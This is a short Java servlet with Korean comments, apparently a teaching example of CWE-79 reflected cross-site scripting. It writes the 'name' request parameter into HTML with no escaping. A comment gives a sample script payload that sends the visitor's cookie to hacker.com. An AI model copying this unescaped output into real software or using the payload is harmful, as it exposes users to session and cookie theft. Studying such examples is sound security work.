import java.io.PrintWriter;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

public class cwe79Service extends HttpServlet {

    protected void doGet(HttpServletRequest request, HttpServletResponse response) throws Exception {

        // 사용자의 입력을 받음
        String name = request.getParameter("name");

        response.setContentType("text/html");
        PrintWriter out = response.getWriter();

        out.println("<html><body>");

        // 입력값을 아무런 검증이나 HTML 이스케이프 없이 그대로 HTML에 출력
        if (name != null) {
            out.println("<h2>환영합니다, " + name + " 님!</h2>");
        }

        // 만약 공격자가 name 파라미터에 
        // <script>document.location='http://hacker.com/steal?cookie='+document.cookie</script>
        // 같은 악성 스크립트를 입력하면,
        // 이 페이지에 방문한 다른 사용자의 브라우저에서 해당 스크립트가 실행되어 쿠키가 탈취됩니다.

        out.println("</body></html>");
    }
}